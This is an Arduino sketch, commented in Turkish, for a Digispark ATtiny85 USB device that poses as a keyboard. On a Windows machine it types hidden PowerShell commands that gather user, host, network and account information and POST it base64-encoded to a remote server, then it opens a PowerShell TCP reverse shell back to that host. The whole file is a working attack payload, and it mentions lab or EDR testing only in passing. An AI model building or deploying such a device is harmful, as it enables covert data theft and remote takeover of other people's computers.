/*
 * ============================================================
 *  win_revshell_exfil.ino
 *  Kart : Digispark ATtiny85 (16.5 MHz) / Micronucleus
 *  Hedef: Windows 10 / 11 (kullanıcı oturumu açık)
 *
 *  Akış:
 *    Win+R -> cmd -> (1) keşif çıktısını dosyaya yaz + base64 + POST
 *                    (2) PowerShell TCP reverse shell
 *
 *  Exfil: %TEMP%\i.txt  ->  base64  ->  POST http://HOST/u/ID
 *  NOT  : AMSI/Defender açıksa payload yakalanabilir (lab/EDR testi).
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1"     /* exfil IP */
#define PORT "4444"         /* reverse shell portu */
#define ID   "win01"

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL
#define KEY_DELAY_MS    10UL    /* PS metni hızlı yazılır; kayıp olursa 15-20 */
#define PRE_WAIT_MS     900UL

/* (1) Keşif -> dosya -> base64 -> HTTP POST
   Tıklanacak satır (cmd içine yazılır):
   powershell -w h -ep b -c "(whoami;hostname;ipconfig;net user)|Out-File
   $env:TEMP\i.txt;$b=[Convert]::ToBase64String([IO.File]::ReadAllBytes(
   $env:TEMP+'\i.txt'));iwr http://HOST/u/ID -Method POST -Body $b"        */
const char CMD_EXFIL[] PROGMEM =
  "powershell -w h -ep b -c \"(whoami;hostname;ipconfig;net user)|Out-File "
  "$env:TEMP\\i.txt;$b=[Convert]::ToBase64String([IO.File]::ReadAllBytes("
  "$env:TEMP+'\\i.txt'));iwr http://" HOST "/u/" ID " -Method POST -Body $b\"";

/* (2) PowerShell TCP reverse shell */
const char CMD_SHELL[] PROGMEM =
  "powershell -w h -ep b -c \"$c=New-Object Net.Sockets.TCPClient('" HOST "'," PORT ");"
  "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
  "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
  "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
  "$r=(iex $d 2>&1|Out-String);$r=$r+'PS> ';"
  "$sb=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}"
  ";$c.Close()\"";

/* ---------------- YARDIMCILAR ---------------- */
static void typeP(const char *s) {
  char c;
  while ((c = (char)pgm_read_byte(s++))) {
    DigiKeyboard.print(c);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

static void typeStr(const char *s) {
  while (*s) {
    DigiKeyboard.print(*s++);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

static void runP(const char *s) {
  typeP(s);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

/* ---------------- ANA AKIŞ ---------------- */
void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);

  /* Win+R -> cmd */
  DigiKeyboard.sendKeyStroke('r', MOD_GUI_LEFT);
  DigiKeyboard.delay(PRE_WAIT_MS);
  typeStr("cmd");
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1500);

  /* 1) keşif + base64 + POST */
  runP(CMD_EXFIL);
  DigiKeyboard.delay(6000);

  /* 2) reverse shell */
  runP(CMD_SHELL);
}

void loop() {
  DigiKeyboard.delay(1000);   /* USB'yi canlı tut */
}
